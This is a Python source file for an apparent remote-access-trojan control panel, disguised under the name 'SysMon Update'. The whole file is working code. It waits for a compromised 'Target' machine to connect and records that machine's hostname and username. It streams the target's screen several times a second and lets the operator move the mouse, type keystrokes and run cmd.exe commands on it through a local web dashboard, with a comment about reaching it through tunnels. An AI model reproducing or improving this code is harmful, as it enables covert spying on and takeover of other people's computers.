#!/usr/bin/env python3
"""
SysMon Update - Web Dashboard
Run on Linux, open http://localhost:8081 in a browser.
"""
import socket
import threading
import json
import struct
import base64
import http.server
import socketserver
import webbrowser
import urllib.parse
import time
import io
from http import HTTPStatus
from PIL import Image

PORT = 5555
WEB_PORT = 8081

def recv_all(sock, n):
    """Receive exactly n bytes."""
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("closed")
        buf += chunk
    return buf

class Controller:
    def __init__(self):
        self.server = None
        self.sock = None
        self.addr = None
        self.running = False
        self.send_lock = threading.Lock()
        self.width = 0
        self.height = 0
        self.image = None          # PNG bytes
        self.image_time = 0
        self.info = {}
        self.send_thread = None

    def start(self):
        self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.server.settimeout(1)
        # Bind IPv4 explicitly - cloudflared/ssh tunnels connect via IPv4
        self.server.bind(('0.0.0.0', PORT))
        self.port = PORT
        self.server.listen(5)
        self.running = True
        print(f"[+] Sync server listening on 0.0.0.0:{self.port}", flush=True)
        threading.Thread(target=self._accept, daemon=True).start()

    def _accept(self):
        while self.running:
            try:
                sock, addr = self.server.accept()
                print(f"[+] Client connected: {addr[0]}", flush=True)
                with self.send_lock:
                    self.sock = sock
                    self.addr = addr
                # Start sender loop for this client
                self.send_thread = threading.Thread(target=self._sender, daemon=True)
                self.send_thread.start()
                # Handle incoming in current thread
                self._receiver(sock)
            except socket.timeout:
                continue
            except Exception as e:
                print(f"[-] Accept error: {e}", flush=True)
                time.sleep(0.5)

    def _receiver(self, sock):
        try:
            while self.running:
                n = struct.unpack('!I', recv_all(sock, 4))[0]
                if n > 50 * 1024 * 1024:  # sanity
                    raise ValueError("message too large")
                payload = recv_all(sock, n)
                msg = json.loads(payload.decode('utf-8'))
                self._on_message(msg)
        except Exception as e:
            print(f"[-] Receiver: {e}", flush=True)
        finally:
            with self.send_lock:
                if self.sock == sock:
                    self.sock = None
                    self.addr = None
            print("[-] Client disconnected", flush=True)

    def _on_message(self, msg):
        t = msg.get('type')
        if t == 'info':
            self.info = msg.get('data', {})
            print(f"[+] Target: {self.info.get('hostname')} / {self.info.get('username')}", flush=True)
        elif t == 'screenshot':
            w, h = msg.get('width', 0), msg.get('height', 0)
            data = msg.get('data', '')
            if w > 0 and h > 0 and data:
                try:
                    raw = base64.b64decode(data)
                    expected = w * h * 3
                    if len(raw) == expected:
                        im = Image.frombytes('RGB', (w, h), raw)
                        # Downscale big screens for speed
                        if w > 1600 or h > 900:
                            im.thumbnail((1600, 900))
                        buf = io.BytesIO()
                        im.save(buf, format='JPEG', quality=70)
                        self.image = buf.getvalue()
                        self.width, self.height = im.size
                        self.image_time = time.time()
                except Exception as e:
                    print(f"[-] Image decode: {e}", flush=True)
        elif t == 'command_result':
            print(f"[+] CMD:\n{msg.get('result','')}", flush=True)

    def _sender(self):
        """Continuously request screenshots from the client."""
        while self.running and self.sock:
            if self.sock:
                self.send({"type": "screenshot"})
            time.sleep(0.12)

    def send(self, msg):
        with self.send_lock:
            if not self.sock:
                return
            try:
                data = json.dumps(msg).encode('utf-8')
                self.sock.sendall(struct.pack('!I', len(data)) + data)
            except Exception:
                pass

    def stop(self):
        self.running = False
        try:
            if self.sock: self.sock.close()
        except: pass
        try:
            if self.server: self.server.close()
        except: pass


class WebHandler(http.server.BaseHTTPRequestHandler):
    controller = None

    def log_message(self, *a):
        pass

    def do_GET(self):
        p = urllib.parse.urlparse(self.path).path
        c = self.controller
        if p == '/':
            self.send_response(200)
            self.send_header('Content-Type', 'text/html; charset=utf-8')
            self.end_headers()
            self.wfile.write(HTML.encode())
        elif p == '/info':
            self._json({
                "connected": c.sock is not None,
                "client": c.addr[0] if c.addr else None,
                "width": c.width, "height": c.height,
                "last": c.image_time,
                "hostname": c.info.get('hostname', ''),
                "username": c.info.get('username', '')
            })
        elif p == '/screen':
            if c.image:
                self.send_response(200)
                self.send_header('Content-Type', 'image/jpeg')
                self.send_header('Cache-Control', 'no-store')
                self.end_headers()
                self.wfile.write(c.image)
            else:
                self.send_response(404)
                self.end_headers()
        elif p == '/mouse':
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            action = q.get('action', [''])[0]
            try:
                x, y = int(q.get('x', [0])[0]), int(q.get('y', [0])[0])
            except ValueError:
                x = y = 0
            button = q.get('button', ['left'])[0]
            if action == 'move':
                c.send({"type": "mouse_move", "x": x, "y": y})
            elif action in ('down', 'up'):
                c.send({"type": "mouse_click", "button": button, "action": action})
            elif action == 'scroll':
                c.send({"type": "mouse_scroll", "delta": int(q.get('delta', [1])[0])})
            self.send_response(200); self.end_headers()
        elif p == '/key':
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            c.send({"type": "key_press", "key": q.get('key', [''])[0],
                    "action": q.get('action', ['down'])[0]})
            self.send_response(200); self.end_headers()
        elif p == '/command':
            q = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
            c.send({"type": "command", "command": q.get('cmd', [''])[0]})
            self.send_response(200); self.end_headers()
        else:
            self.send_response(404); self.end_headers()

    def _json(self, obj):
        self.send_response(200)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Cache-Control', 'no-store')
        self.end_headers()
        self.wfile.write(json.dumps(obj).encode())


HTML = r'''<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>SysMon Dashboard</title>
<style>
*{margin:0;padding:0;box-sizing:border-box}
body{font-family:'Segoe UI',sans-serif;background:#12141c;color:#ddd;display:flex;flex-direction:column;height:100vh}
.header{background:#1b1e2b;padding:12px 18px;display:flex;align-items:center;gap:12px;border-bottom:2px solid #2a2e40}
.header h1{font-size:18px;color:#4da3ff}
.status{padding:6px 12px;border-radius:4px;font-weight:bold;font-size:13px}
.status.on{background:#1f8f5f}.status.off{background:#a33}
.spacer{flex:1}
button{padding:7px 14px;border:0;border-radius:4px;cursor:pointer;font-weight:bold;color:#fff}
.main{display:flex;flex:1;min-height:0;padding:12px;gap:12px}
.screen-box{flex:1;background:#000;border-radius:8px;position:relative;overflow:hidden;display:flex;align-items:center;justify-content:center}
#screen{max-width:100%;max-height:100%;object-fit:contain;cursor:crosshair}
.hint{color:#666;position:absolute;font-size:16px}
.side{width:280px;background:#1b1e2b;border-radius:8px;padding:14px;overflow:auto}
.side h3{color:#4da3ff;font-size:14px;margin:12px 0 8px}
.box{background:#11131b;padding:10px;border-radius:5px;font-size:12px;line-height:1.8;word-break:break-all}
.lbl{color:#888}
.cmd{display:flex;gap:5px;margin-top:8px}
.cmd input{flex:1;background:#11131b;border:0;border-radius:4px;padding:8px;color:#ddd;min-width:0}
#coords{position:absolute;top:8px;left:8px;background:#000a;padding:4px 8px;border-radius:4px;font-size:12px;z-index:2}
</style></head><body>
<div class="header"><h1>🖥️ SysMon Dashboard</h1>
<span id="status" class="status off">Waiting...</span><span class="spacer"></span>
<button style="background:#a33" onclick="stop()">Stop</button></div>
<div class="main"><div class="screen-box" id="box">
<span id="hint" class="hint">Waiting for client connection...</span>
<span id="coords">Mouse: 0,0</span>
<img id="screen" style="display:none" onmousemove="mm(event)" onmousedown="md(event)" onmouseup="mu(event)" oncontextmenu="return false">
</div><div class="side">
<h3>📊 Status</h3><div class="box">
<div><span class="lbl">Client:</span> <span id="client">-</span></div>
<div><span class="lbl">Host:</span> <span id="host">-</span></div>
<div><span class="lbl">Resolution:</span> <span id="res">-</span></div>
<div><span class="lbl">FPS:</span> <span id="fps">0</span></div>
<div><span class="lbl">Last frame:</span> <span id="last">-</span></div></div>
<h3>⌨️ Keyboard</h3><div class="box">Type anywhere on the page to send keystrokes to the remote machine. Ctrl / Alt / Shift / Enter / Esc / arrows are supported.</div>
<h3>🔧 Command</h3><div class="cmd"><input id="cmd" placeholder="cmd.exe command..." onkeydown="if(event.key==='Enter')run()"><button style="background:#4da3ff" onclick="run()">Run</button></div></div></div>
<script>
const img=document.getElementById('screen');let frames=0,lastT=Date.now(),scaleX=1,scaleY=1;
function info(){fetch('/info').then(r=>r.json()).then(d=>{
 const on=d.connected;
 document.getElementById('status').className='status '+(on?'on':'off');
 document.getElementById('status').textContent=on?'Connected':'Waiting...';
 document.getElementById('client').textContent=d.client||'-';
 document.getElementById('host').textContent=d.hostname||'-';
 document.getElementById('res').textContent=d.width&&d.height?d.width+'x'+d.height:'-';
 if(on){img.style.display='block';document.getElementById('hint').style.display='none';
   const r=img.getBoundingClientRect();if(d.width&&r.width)scaleX=d.width/r.width,scaleY=d.height/r.height;
   grab();
 }else{img.style.display='none';document.getElementById('hint').style.display='block';}
 setTimeout(info,400);
}).catch(()=>setTimeout(info,1000));}
function grab(){img.src='/screen?t='+Date.now();}
img.onload=()=>{frames++;const n=Date.now();if(n-lastT>=1000){document.getElementById('fps').textContent=frames;
 document.getElementById('last').textContent=new Date().toLocaleTimeString();frames=0;lastT=n;}grab();};
img.onerror=()=>setTimeout(grab,300);
function pos(e){const r=img.getBoundingClientRect();return [Math.round((e.clientX-r.left)*scaleX),Math.round((e.clientY-r.top)*scaleY)];}
function mm(e){const [x,y]=pos(e);document.getElementById('coords').textContent='Mouse: '+x+','+y;fetch('/mouse?action=move&x='+x+'&y='+y);}
function md(e){e.preventDefault();const b=e.button===2?'right':'left';fetch('/mouse?action=down&button='+b);setTimeout(()=>fetch('/mouse?action=up&button='+b),60);}
function mu(e){}
document.addEventListener('keydown',e=>{if(e.target.tagName==='INPUT')return;let k=e.key;if(k===' ')k='space';fetch('/key?key='+encodeURIComponent(k)+'&action=down');setTimeout(()=>fetch('/key?key='+encodeURIComponent(k)+'&action=up'),80);});
function run(){const c=document.getElementById('cmd').value;if(c){fetch('/command?cmd='+encodeURIComponent(c));document.getElementById('cmd').value='';}}
function stop(){fetch('/stop').then(()=>location.reload());}
info();
</script></body></html>'''


class ReuseServer(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    c = Controller()
    Controller.current = c
    WebHandler.controller = c
    c.start()
    with ReuseServer(('', WEB_PORT), WebHandler) as web:
        print(f"[+] Dashboard: http://localhost:{WEB_PORT}", flush=True)
        try:
            webbrowser.open(f"http://localhost:{WEB_PORT}")
        except:
            pass
        try:
            while c.running:
                web.handle_request()
        except KeyboardInterrupt:
            c.stop()


if __name__ == '__main__':
    main()
